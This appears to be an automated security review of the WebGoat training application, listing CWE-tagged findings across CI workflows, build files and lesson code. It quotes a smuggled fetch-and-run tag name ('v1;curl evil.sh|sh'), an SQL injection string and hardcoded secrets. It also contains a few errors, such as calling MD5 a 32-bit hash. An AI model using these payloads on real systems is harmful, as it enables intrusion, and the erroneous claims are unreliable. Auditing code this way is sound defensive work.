
## .github/workflows/build.yml

_No vulnerabilities found._

## .github/workflows/release.yml

### [HIGH] Unquoted `github.ref_name` / `env` interpolation in shell `run:` steps (script injection)
- **File**: `.github/workflows/release.yml:25`
- **CWE**: CWE-78
- **Evidence**:
```
        - name: "Set labels for ${{ github.ref }}"
          run: |
            echo "WEBGOAT_TAG_VERSION=${{ github.ref_name }}" >> $GITHUB_ENV
            WEBGOAT_MAVEN_VERSION=${{ github.ref_name }}
            echo "WEBGOAT_MAVEN_VERSION=${WEBGOAT_MAVEN_VERSION:1}" >> $GITHUB_ENV
        - name: Build with Maven
          run: |
            mvn --no-transfer-progress versions:set -DnewVersion=${{ env.WEBGOAT_MAVEN_VERSION }}
```
- **Explanation**: The tag name (`github.ref_name`) is interpolated directly into a `run:` script, and the derived `WEBGOAT_MAVEN_VERSION` is again interpolated unquoted into another script. Git tag names are attacker-controllable (any character except a few ref-format disallowed ones, e.g. `;`, `$()`, backticks, `&`, `|` are permitted). A tag such as `v1;curl evil.sh|sh` would cause the workflow shell to execute attacker-supplied commands in a job with `contents: write`, DockerHub credentials (`secrets.DOCKERHUB_TOKEN` used later), and release-publishing rights — leading to artifact tampering and credential exfiltration. Values from `env`/contexts should be passed via `env:` blocks and referenced as `"$VAR"` (or quoted shell variables), never `${{ }}`-inlined into shell.

### [MEDIUM] Unpinned third-party actions (supply-chain risk)
- **File**: `.github/workflows/release.yml:16`
- **CWE**: CWE-829
- **Evidence**:
```
        - uses: actions/checkout@v7
```
```
        - name: "Login to dockerhub"
          uses: docker/login-action@v4.7.0
```
```
          uses: softprops/action-gh-release@v3
```
- **Explanation**: Actions are referenced by mutable major tags/version tags (`@v7`, `@v3`, `@v1.5.0`, `devops-infra/action-commit-push`, `devops-infra/action-pull-request`) rather than pinned to commit SHAs. A compromised or re-tagged upstream action would execute arbitrary code in a job that handles `GITHUB_TOKEN` with write permissions, DockerHub credentials, and release/publish rights. Pinning to full-length commit SHAs mitigates this.

_Note: The `if: github.repository == 'WebGoat/WebGoat'` guard and `environment: release` on the release job are reasonable; no other concrete vulnerabilities (secrets in logs, SSRF, injection in the PR step beyond the same ref-name pattern) were found._

## Dockerfile

### [LOW] Unpinned base image tag
- **File**: `Dockerfile:2`
- **CWE**: CWE-1104
- **Evidence**:
```
FROM docker.io/eclipse-temurin:25-jdk-noble
```
- **Explanation**: The base image is referenced by a mutable tag rather than an immutable digest. A rebuilt/retagged `eclipse-temurin:25-jdk-noble` can change the runtime contents delivered to users, enabling upstream supply-chain drift or the introduction of compromised/insecure base layers without any change in this Dockerfile.

## pom.xml

### [LOW] Plugins declared without pinned versions (build-helper, failsafe, jacoco, dependency-check, clean)
- **File**: `pom.xml:501`
- **CWE**: CWE-1104 (Use of Unmaintained Third Party Components) / CWE-829 (Inclusion of Functionality from Untrusted Control Sphere)
- **Evidence**:
```
  <plugin>
    <groupId>org.codehaus.mojo</groupId>
    <artifactId>build-helper-maven-plugin</artifactId>
    <executions>
      <execution>
        <id>add-integration-test-source-as-test-sources</id>
```
```
  <plugin>
    <groupId>org.apache.maven.plugins</groupId>
    <artifactId>maven-failsafe-plugin</artifactId>
    <configuration>
```
```
    <plugin>
      <groupId>org.owasp</groupId>
      <artifactId>dependency-check-maven</artifactId>
      <configuration>
```
```
    <plugin>
      <groupId>org.apache.maven.plugins</groupId>
      <artifactId>maven-clean-plugin</artifactId>
```
```
      <plugin>
        <groupId>org.jacoco</groupId>
        <artifactId>jacoco-maven-plugin</artifactId>
```
- **Explanation**: These build plugins have no `<version>` (unlike the otherwise pinned `maven-surefire-plugin`, `maven-compiler-plugin`, `maven-enforcer-plugin`, and `spotless-maven-plugin`). Maven resolves missing plugin versions from the remote repository metadata at build time, so the exact build tooling is non-deterministic and the build can silently pull whatever the latest published release is. This weakens build integrity and reproducibility (a compromised/typosquatted plugin release or unexpected upstream change executes arbitrary code in the build). Pinning versions (e.g., the already-managed `maven-failsafe-plugin.version`) and using the existing `*.version` properties would fix it.

Note: the intentionally vulnerable dependencies (jjwt 0.9.1, xstream 1.4.5, etc.) are not reported — the pom explicitly marks these "do not update necessary for lesson", and WebGoat is a deliberately insecure training application.

## src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java

### [CRITICAL] Deserialization-triggered OS command execution (insecure deserialization)
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:67`
- **CWE**: CWE-502 (Insecure Deserialization) / CWE-78 (OS Command Injection)
- **Evidence**:
```java
private void readObject(ObjectInputStream stream) throws Exception {
  stream.defaultReadObject();
  ...
  if ((taskAction.startsWith("sleep") || taskAction.startsWith("ping"))
      && taskAction.length() < 22) {
    log.info("about to execute: {}", taskAction);
    try {
      Process p = Runtime.getRuntime().exec(taskAction);
```
- **Explanation**: The class is `Serializable` and `readObject()` performs a controlled side effect during deserialization: it executes an attacker-controlled `taskAction` string via `Runtime.exec()`. Any component that deserializes attacker-supplied data (e.g., a saved session/task payload, an object received over a trusted-looking channel) will run the actor-supplied command. The guard (`startsWith("sleep") || startsWith("ping")` and `length < 22`) is trivially weak: `taskAction.length()` counts UTF-16 code units, and allowlisted verbs are followed by attacker-controlled arguments, so commands such as `sleep 60` or `ping 8.8.8.8` (or any ping/argument payload that fits the length limit) are executed with the privileges of the JVM — unauthenticated RCE/DoS with no user interaction beyond delivering a serialized object. There is also no access control or authenticity check on the serialized payload.

### [HIGH] Arbitrary command execution despite partial input validation
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:63`
- **CWE**: CWE-78
- **Evidence**:
```java
if ((taskAction.startsWith("sleep") || taskAction.startsWith("ping"))
    && taskAction.length() < 22) {
  Process p = Runtime.getRuntime().exec(taskAction);
```
- **Explanation**: The validation only checks prefix and length, not argument safety or semantics. An attacker controlling the deserialized `taskAction` can issue a real operating-system command (e.g., `ping` to an internal/external host for SSRF-like/network probing, or `sleep` to stall the JVM/threads) and observe results via logged output (and side effects), while the `readObject` path runs during deserialization without any authorization check. Combined with insecure deserialization, this yields unauthenticated command execution rather than mere validation failure.

### [MEDIUM] Serialization relies on untrusted/unchecked input with no integrity or type checks
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:46`
- **CWE**: CWE-502
- **Evidence**:
```java
private void readObject(ObjectInputStream stream) throws Exception {
  stream.defaultReadObject();
```
- **Explanation**: `defaultReadObject()` allows a full Java deserialization of the object graph. The class is directly deserializable and performs an action during deserialization without validating the serialized source, class, or context. This is the classic insecure-deserialization primitive: any caller that passes an attacker-controlled byte stream will trigger the command-execution path in `readObject()`, bypassing any intended input validation that assumes the object was created honestly.

## src/main/java/org/owasp/webgoat/container/MvcConfiguration.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java

### [HIGH] Actuator endpoints exposed to the world
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:45`
- **CWE**: CWE-306
- **Evidence**:
```
"/actuator/**")
    .permitAll()
```
- **Explanation**: `/actuator/**` is permitted without authentication, exposing Spring Boot Actuator endpoints (health, info, metrics, env, beans, heapdump, etc.). Depending on which endpoints are exposed, unauthenticated users can read internal application state, environment/config values (including secrets), and in some cases trigger operations — an information disclosure and insecure configuration flaw.

### [HIGH] CSRF protection disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:71`
- **CWE**: CWE-352
- **Evidence**:
```
.csrf(csrf -> csrf.disable())
```
- **Explanation**: Disabling CSRF protection means any state-changing request (forms, REST POSTs such as `/mail`) can be triggered from an attacker-controlled origin using a victim's authenticated session. Attackers can perform actions in the victim's name (create/delete resources, send mail) without the victim's knowledge.

### [HIGH] Passwords stored/verified with plaintext (NoOp) encoder
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:97`
- **CWE**: CWE-256
- **Evidence**:
```
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: `NoOpPasswordEncoder` performs no password hashing — credentials are handled in cleartext. Any passwords persisted or logged by the application are effectively plaintext, and comparison is subject to arbitrary injection/leakage paths. If credentials leak (database, logs, memory), all users' passwords are immediately compromised.

### [MEDIUM] Security headers disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:72`
- **CWE**: CWE-693
- **Evidence**:
```
.headers(headers -> headers.disable())
```
- **Explanation**: All Spring Security security headers (CSP, HSTS, X-Content-Type-Options, X-Frame-Options, Referrer-Policy, etc.) are disabled, removing standard browser mitigations. This increases exposure to XSS, clickjacking, MIME-sniffing, and referrer leakage across the application.

### [MEDIUM] Unauthenticated mail-submission endpoint
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:50`
- **CWE**: CWE-306
- **Evidence**:
```
.requestMatchers(HttpMethod.POST, "/mail")
.permitAll()
```
- **Explanation**: POSTing to `/mail` is allowed without authentication, so any anonymous client can invoke mail delivery/submission functionality. An attacker can spam or create mail entries in bulk, abuse the mail subsystem, or probe downstream handlers — and because CSRF is also disabled, cross-origin pages can trigger these requests from victims' browsers as well.

## src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java

### [HIGH] Unauthenticated destructive delete of all users' mail
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:67`
- **CWE**: CWE-862 (Missing Authorization)
- **Evidence**:
```java
@DeleteMapping("/mail")
@ResponseStatus(HttpStatus.ACCEPTED)
public void deleteAllMail() {
  mailboxRepository.deleteAll();
}
```
- **Explanation**: The `DELETE /mail` endpoint takes no `Authentication` argument, performs no authorization check, and calls `mailboxRepository.deleteAll()`, which wipes every email in the mailbox repository regardless of recipient. Any unauthenticated or low-privilege user can destroy all users' mail (data destruction / broken access control).

### [MEDIUM] Unauthenticated email injection with arbitrary recipient
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:58`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key) / CWE-284
- **Evidence**:
```java
@PostMapping("/mail")
@ResponseStatus(HttpStatus.CREATED)
public void sendEmail(@RequestBody Email email) {
  email.setTime(LocalDateTime.now());
  mailboxRepository.save(email);
}
```
- **Explanation**: Any client can POST an `Email` object with any recipient, subject, and body, which is immediately persisted. There is no check that the caller is authorized to send mail, nor that the recipient matches the caller's identity; an attacker can inject spoofed messages into another user's mailbox (e.g., into the mailbox rendered by `GET /mail`), enabling phishing-style misuse and unauthorized mail creation.

Note: the mailbox is intentionally vulnerable for training (WebGoat), but these are real, exploitable authorization/validation weaknesses in the code as written.

## src/main/java/org/owasp/webgoat/container/users/UserService.java

### [HIGH] SQL injection via unescaped username in schema creation
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:78`
- **CWE**: CWE-89
- **Evidence**:
```
jdbcTemplate.execute("CREATE SCHEMA \"" + webGoatUser.getUsername() + "\" authorization dba");
```
- **Explanation**: `webGoatUser.getUsername()` originates from user-controlled input (registration via `addUser`). The username is concatenated directly into a SQL statement and executed. A username containing a `"` (or otherwise crafted content) breaks out of the schema-name identifier and allows arbitrary SQL to run with the database user's privileges during user creation/login. An attacker who can register/create a user can inject arbitrary schema/DDL statements against the database.

### [HIGH] Account-takeover via password overwrite in addUser
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:46-47`
- **CWE**: CWE-640 / CWE-306
- **Evidence**:
```
var userAlreadyExists = userRepository.existsByUsername(username);
var webGoatUser = userRepository.save(new WebGoatUser(username, password));
```
- **Explanation**: Regardless of whether the username already exists, `userRepository.save(new WebGoatUser(username, password))` is executed, overwriting the stored credentials with the attacker-supplied password. The `userAlreadyExists` check only gates the welcome email/lesson creation, not the save. Any caller permitted to invoke `addUser` (e.g., a registration endpoint) can overwrite an existing account's password and authenticate as that user.

### [LOW] Plaintext password storage
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:47`
- **CWE**: CWE-256
- **Evidence**:
```
var webGoatUser = userRepository.save(new WebGoatUser(username, password));
```
- **Explanation**: The password is persisted exactly as supplied (no hashing); this is intentional in WebGoat's training design (`NoOpPasswordEncoder`), but if deployed outside a training context, anyone with database access can read every user's password and impersonate them.

## src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java

### [HIGH] Authentication/authorization bypass via insufficient question-key validation in verifyAccount
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:63`
- **CWE**: CWE-287 (Improper Authentication) / CWE-863
- **Evidence**:
```
if (submittedQuestions.containsKey("secQuestion0")
    && !submittedQuestions.get("secQuestion0").equals(...)) {
  return false;
}
if (submittedQuestions.containsKey("secQuestion1")
    && !submittedQuestions.get("secQuestion1").equals(...)) {
  return false;
}
return true;
```
- **Explanation**: `verifyAccount` only rejects a submission when a *recognized* question key is present with a wrong answer. Because the only structural check is that the map has the same size as the expected question count (2), an attacker can submit any two key/value pairs (e.g. `{"foo":"x","bar":"y"}`). The size check passes, but neither `secQuestion0` nor `secQuestion1` is present, so both per-question checks are skipped and the method returns `true`, granting account verification without knowing any actual answers. Additionally, the security-question answers and the target `verifyUserId`/question store are hardcoded in source, and `didUserLikelylCheat` (the only cheat-detection aid) is bypassable in the same way, so the bypass is silent. Note this is intentional flaw code in the WebGoat training app, but as written it is a genuine authentication-bypass weakness.

### [LOW] Hardcoded security-question answers and user id in source
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:14`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
private static final Integer verifyUserId = 1223445;
...
userSecQuestions.put("secQuestion0", "Dr. Watson");
userSecQuestions.put("secQuestion1", "Baker Street");
```
- **Explanation**: Sensitive verification credential material is committed in plaintext in the source tree, so anyone with source access (or anyone reversing the deployed artifact) can read the expected answers and impersonate the account. In a production context this would be a critical secret-management failure; as WebGoat it is the intentional lesson fixture.

## src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java

### [CRITICAL] SQL injection via string concatenation in PreparedStatement
- **File**: `src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java:45`
- **CWE**: CWE-89
- **Evidence**:
```
PreparedStatement statement =
    connection.prepareStatement(
        "select password from challenge_users where userid = '"
            + username_login
            + "' and password = '"
            + password_login
            + "'");
```
- **Explanation**: Although a `PreparedStatement` is used, the values are concatenated into the SQL text before preparation, so no parameter binding protects the query. An attacker supplies `password_login` containing a single quote and SQL to break out of the literal (e.g., a crafted value such as `' OR '1'='1`), altering the query logic and retrieving or manipulating the `challenge_users` table. This can bypass the intended credential check, expose stored passwords, or otherwise compromise the database behind the application. The fix is to use bound `?` parameters for both `username_login` and `password_login`.

## src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java

### [MEDIUM] RSA generated with tiny public exponents (Fermat primes)

- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java:42`
- **CWE**: CWE-326
- **Evidence**:
```java
  KeyPairGenerator keyPairGenerator = KeyPairGenerator.getInstance("RSA");
  RSAKeyGenParameterSpec kpgSpec =
      new RSAKeyGenParameterSpec(
          2048, FERMAT_PRIMES[new SecureRandom().nextInt(FERMAT_PRIMES.length)]);
```
and
```java
  private static final BigInteger[] FERMAT_PRIMES = {
    BigInteger.valueOf(3),
    BigInteger.valueOf(5),
    BigInteger.valueOf(17),
    BigInteger.valueOf(257),
    BigInteger.valueOf(65537)
  };
```
- **Explanation**: The key generation uses public exponents as small as 3 (and 5, 17, 257) instead of the standard 65537. With a small public exponent, RSA key recovery and message recovery attacks become feasible: messages whose integer value is below N^(1/e) are trivially recovered by direct modular exponentiation, and small exponents are exploitable via Håstad's broadcast/common-modulus attacks (known plaintext on multiple messages encrypted under the same or related moduli). An attacker who can observe ciphertexts (or multiple signatures over related values) can recover plaintext or attack the RSA parameter generation, defeating the purpose of an otherwise 2048-bit RSA key. The randomized prime selection also means the exponent is unpredictable to implementers, making the weakness easy to overlook. Standard deployments should use the default 65537 exponent (the commented-out `keyPairGenerator.initialize(2048)` path) rather than a Fermat-prime exponent.

_No other vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java

This file is part of WebGoat, a deliberately vulnerable training application, so several weaknesses are intentional lesson design (e.g., MD5 usage). I still flag the concrete weaknesses present, but note that they are the intended teaching targets rather than unintended defects:

### [MEDIUM] Unsalted, cryptographically weak hashing of secrets (MD5)
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:39-42`
- **CWE**: CWE-328 (Weak Hashing) / CWE-916
- **Evidence**:
```
MessageDigest md = MessageDigest.getInstance("MD5");
md.update(secret.getBytes());
byte[] digest = md.digest();
```
- **Explanation**: Secrets from a tiny hardcoded list ("secret", "admin", "password", "123456", "passw0rd") are hashed with unsalted MD5 (32-bit output space, trivially crackable/rainbow-tabled). An attacker with the hash can recover the secret via brute force/dictation and bypass the lesson's security property. This is the intentional teaching point, but the same pattern is exploitable if the code were reused in a real application.

### [LOW] Non-cryptographic random source for secret selection
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:37`
- **CWE**: CWE-338 (Cryptographically Weak PRNG)
- **Evidence**:
```
String secret = SECRETS[new Random().nextInt(SECRETS.length)];
```
- **Explanation**: `java.util.Random` is a deterministic PRNG (seeded with system time/current time). An attacker who can observe timing or hashable output can predict which of the five secrets is chosen and reconstruct the preimage trivially. In a real setting this would completely defeat secret generation.

### [LOW] Timing-unsafe secret comparison
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:74`
- **CWE**: CWE-208 (Observable Timing Discrepancy)
- **Evidence**:
```
if (answer_pwd1.equals(md5Secret) && answer_pwd2.equals(sha256Secret)) {
```
- **Explanation**: `String.equals` is not constant-time; an attacker measuring response time can recover the expected secrets byte-by-byte. Minor here due to the small secret space, but it is a real weakness pattern.

### [LOW] Session storage of cleartext secrets / stale session state
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:44,58`
- **CWE**: CWE-200 (Exposure of Sensitive Information) / CWE-922
- **Evidence**:
```
request.getSession().setAttribute("md5Secret", secret);
...
request.getSession().setAttribute("sha256Secret", secret);
```
- **Explanation**: Cleartext secrets are stored in server-side session attributes; if session data is serialized, logged, or a session is hijacked, secrets leak. Also `getSha256` reads attribute `"sha256"` but stores `"sha256Hash"`, so the cached value is never reused and a fresh secret/hash is regenerated per call — an inconsistency that undermines repeatability of the lesson (e.g., the stored session secret does not match the served hash).

_No unintended high-severity defects beyond these are present beyond the intentional lesson design._

## src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java

### [HIGH] Private key disclosure endpoint returns RSA private key to any caller
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java:37`
- **CWE**: CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor)
- **Evidence**:
```java
  @RequestMapping(path = "/crypto/signing/getprivate", produces = MediaType.TEXT_HTML_VALUE)
  @ResponseBody
  public String getPrivateKey(HttpServletRequest request)
      throws NoSuchAlgorithmException, InvalidAlgorithmParameterException {

    String privateKey = (String) request.getSession().getAttribute("privateKeyString");
    if (privateKey == null) {
      KeyPair keyPair = CryptoUtil.generateKeyPair();
      privateKey = CryptoUtil.getPrivateKeyInPEM(keyPair);
      request.getSession().setAttribute("privateKeyString", privateKey);
      request.getSession().setAttribute("keyPair", keyPair);
    }
    return privateKey;
  }
```
- **Explanation**: The `GET /crypto/signing/getprivate` endpoint unconditionally returns the PEM-encoded RSA private key (and generates one on first call) with no authentication, authorization, or restriction on which caller receives it. Any client that reaches this endpoint obtains the full private key for the key pair used for signing, allowing it to forge signatures that the server (and verifiers relying on the matching public key) will accept — a complete bypass of the intended signature protection. In a non-training deployment this is critical; in production any reachable instance must never expose private key material over HTTP.

### [LOW] Unhandled null session state in verify endpoint
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java:59`
- **CWE**: CWE-476 (NULL Pointer Dereference)
- **Evidence**:
```java
    KeyPair keyPair = (KeyPair) request.getSession().getAttribute("keyPair");
    RSAPublicKey rsaPubKey = (RSAPublicKey) keyPair.getPublic();
```
- **Explanation**: If the `keyPair` session attribute is missing (e.g., expired session, direct POST), `keyPair.getPublic()` throws a NullPointerException, producing a 500 / stack trace. Low severity: availability-only robustness issue with limited data exposure, not an exploit chain by itself.

Note: This repository is WebGoat, an intentionally vulnerable training application; the private-key exposure above is deliberate lesson behavior rather than an accidental defect. The review is still provided against the code as written.

## src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java

### [HIGH] Untrusted `ObjectInputStream.readObject()` (insecure deserialization)
- **File**: `src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java:45`
- **CWE**: CWE-502
- **Evidence**:
```
b64token = token.replace('-', '+').replace('_', '/');

try (ObjectInputStream ois =
    new ObjectInputStream(new ByteArrayInputStream(Base64.getDecoder().decode(b64token)))) {
  ...
  Object o = ois.readObject();
```
- **Explanation**: The `token` request parameter is decoded and passed to `ObjectInputStream.readObject()` with no type filtering or allowlisting, so an arbitrary serialized object (e.g., exploiting any deserializable payload present on the classpath) is instantiated. Impact is arbitrary object instantiation /, in a real-world deployment, remote code execution via known gadget chains. Important context: this is the OWASP WebGoat training application, where the vulnerability is **deliberately introduced and documented** as a "Insecure Deserialization" lesson. In that context it is intended training material, not an oversight — but the same pattern must never be used in production code; any non-training use of this pattern would be exploitable as described.

Note: as this is a deliberately insecure training app, this is the expected, intentional behavior of the lesson rather than an accidental flaw. No other issues (e.g., hardcoded secrets, injection, insecure config) are present in the shown code.

## src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java

### [HIGH] Predictable session/authentication ID generation
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:25`
- **CWE**: CWE-338 (Use of Cryptographically Weak Pseudo-Random Number Generator / predictable identifier)
- **Evidence**:
```java
private static long id = new Random().nextLong() & Long.MAX_VALUE;
...
private static final Supplier<String> GENERATE_SESSION_ID =
    () -> ++id + "-" + Instant.now().toEpochMilli();
```
- **Explanation**: Session identifiers are constructed from a single shared, monotonically incrementing counter (`++id`) plus a millisecond timestamp. After the initial random seed, IDs are fully sequential and predictable (e.g., `12345-1735689600000`, then `12346-...`). Any client can enumerate or guess another user's session ID — including ones flagged as `authenticated=true` (lines 55-61) — and present it to the server via `authentication.getId()` at line 40-44, where it is accepted as authenticated simply because the ID exists in the in-memory `sessions` queue. This enables session hijacking: an attacker who learns or guesses a victim's ID is granted the victim's authenticated session with no proof of identity. (Note: this appears to be intentionally insecure code from the WebGoat "hijacksession" lesson — the `// weak id value and mechanism` comment confirms it — so it should not be deployed outside a lab environment.)

### [MEDIUM] Session acceptance by ID lookup without token binding
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:40`
- **CWE**: CWE-613 (Insufficient Session Expiration / invalid session state management)
- **Evidence**:
```java
if (StringUtils.isNotEmpty(authentication.getId())
    && sessions.contains(authentication.getId())) {
  authentication.setAuthenticated(true);
  return authentication;
}
```
- **Explanation**: Authentication is granted solely on the presence of a matching ID string in the in-memory queue, regardless of client identity, IP, or freshness. There is no server-issued unguessable token, no expiry, and no binding to the originating client, so any transmitted ID is sufficient to impersonate the authenticated holder — the core session-hijack flaw.

## src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java

### [HIGH] Insecure Direct Object Reference — unauthorized edit of another user's profile
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java:40`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```
@PutMapping(path = "/IDOR/profile/{userId}", consumes = "application/json")
@ResponseBody
public AttackResult completed(
    @PathVariable("userId") String userId, @RequestBody UserProfile userSubmittedProfile) {

  String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
  // ... not checking for proper authorization
  UserProfile currentUserProfile = new UserProfile(userId);
  if (userSubmittedProfile.getUserId() != null
      && !userSubmittedProfile.getUserId().equals(authUserId)) {
    currentUserProfile.setColor(userSubmittedProfile.getColor());
    currentUserProfile.setRole(userSubmittedProfile.getRole());
```
- **Explanation**: The endpoint takes an attacker-controlled `userId` path variable and copies the submitted `color`/`role` onto that profile without verifying the authenticated user owns it (only a check that the submitted id differs from the auth id — and notably no ownership check of `userId` vs `authUserId` at all). Any authenticated user can overwrite another user's profile and escalate privileges (e.g., set `role <= 1`). Note this is WebGoat, a deliberately vulnerable training application — the vulnerability is intentional and designed for the lesson, but it is a real, working IDOR by default.

_No vulnerabilities found._ in all other respects — though the above finding stands, and is the sole purpose of this file's lesson.

## src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java

### [HIGH] Missing horizontal access control / IDOR on profile lookup
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java:49-51`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```
if (userId != null && !userId.equals(authUserId)) {
  // on the right track
  UserProfile requestedProfile = new UserProfile(userId);
  // secure code would ensure there was a horizontal access control check prior to dishing up
  // the requested profile
```
- **Explanation**: Any authenticated session can request `/IDOR/profile/{userId}` with an arbitrary `userId` and, because no authorization check ties the requested profile to the caller's identity, the endpoint returns that user's profile data (`requestedProfile.profileToMap()`). An attacker can enumerate other users' profile data by iterating identifiers. (Note: this file is WebGoat's intentionally vulnerable IDOR training lesson, so the missing check is deliberate for the exercise; it is still the exploitable defect in the code as shown.)

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java

### [HIGH] Expired JWT accepted for token refresh
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:124`
- **CWE**: CWE-347
- **Evidence**:
```java
      } catch (ExpiredJwtException e) {
        user = (String) e.getClaims().get("user");
        refreshToken = (String) json.get("refresh_token");
      }

      if (user == null || refreshToken == null) {
        return ResponseEntity.status(HttpStatus.UNAUTHORIZED).build();
      } else if (validRefreshTokens.contains(refreshToken)) {
```
- **Explanation**: In the refresh flow, an expired access token is caught and its claims (including `user`) are still honored. An attacker who obtains or captures an expired token (or a token with an already-past `exp`) can present it along with a valid refresh token and receive a brand-new valid `access_token`/`refresh_token` pair via `createNewTokens(user)`. The expiration check is effectively waived, breaking token expiration as an enforcement mechanism.

### [MEDIUM] Hardcoded credentials and signing secret in source
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:45`
- **CWE**: CWE-798
- **Evidence**:
```java
  public static final String PASSWORD = "bm5nhSkxCXZkKRy4";
  private static final String JWT_PASSWORD = "bm5n3SkxCX4kKRy4";
```
- **Explanation**: The login password for the hardcoded user (`Jerry`) and the HMAC signing key for JWTs are committed in plaintext in the source tree. Anyone with access to the repository (or the deployed artifact) can forge valid HS512-signed JWTs for arbitrary users (e.g., `Tom`) and log in as `Jerry`, completely bypassing authentication.

Note: the file is an intentional deliberately-vulnerable WebGoat training lesson, but per the review criteria these are the concrete findings present in the code.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java

### [HIGH] Predictable HMAC key derived from a tiny wordlist with a non-cryptographic Random
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:37`
- **CWE**: CWE-321
- **Evidence**:
```
  public static final String[] SECRETS = {
    "victory", "business", "available", "shipping", "washington"
  };
  public static final String JWT_SECRET =
      TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
```
- **Explanation**: The signing key is selected from only five hardcoded words using `java.util.Random` (not a CSPRNG) and is fully computable by anyone reading the source. An attacker can verify each candidate by re-signing and comparing, then forge JWTs for any subject, including swapping the `username` claim to `WebGoat`, which the `/JWT/secret` endpoint treats as a successful authentication (`WEBGOAT_USER.equalsIgnoreCase(user)`). This breaks the integrity/authenticity guarantees of the HS256 token and grants unauthenticated access to whatever the lesson gates.

### [MEDIUM] Hard-coded application-level credential anchor and weak secret-at-rest
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:34`
- **CWE**: CWE-798
- **Evidence**:
```
  public static final String[] SECRETS = {
    "victory", "business", "available", "shipping", "washington"
  };
```
- **Explanation**: The five candidate secrets ship in the source tree, so the effective HMAC key has only log2(5) ≈ 2.3 bits of entropy plus selection through `Random`, which is also predictable from seed state. This is a hardcoded, low-entropy credential used for token signing, enabling offline brute-force/forge of signed tokens.

Note: this repository is the intentionally vulnerable WebGoat training courseware, so the weakness is deliberate lesson content. If this file is ever copied into a non-training deployment, it must not be used as-is.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java

### [HIGH] Hardcoded JWT signing secret
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:56`
- **CWE**: CWE-798
- **Evidence**:
```
public static final String JWT_PASSWORD = TextCodec.BASE64.encode("victory");
```
- **Explanation**: The HMAC signing key for the `access_token` cookie is a hardcoded, source-visible value (`"victory"` base64-encoded). Anyone with read access to the source (or the deployed artifact) can forge arbitrary, validly-signed JWTs — including tokens with `admin=true` — and thereby reach the admin-only `/JWT/votings` reset endpoint and vote flows.

### [HIGH] Substring (not exact-match) user validation bypasses user authentication
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:111`
- **CWE**: CWE-287
- **Evidence**:
```
if (validUsers.contains(user)) {
```
(also used at lines 144 and 180)
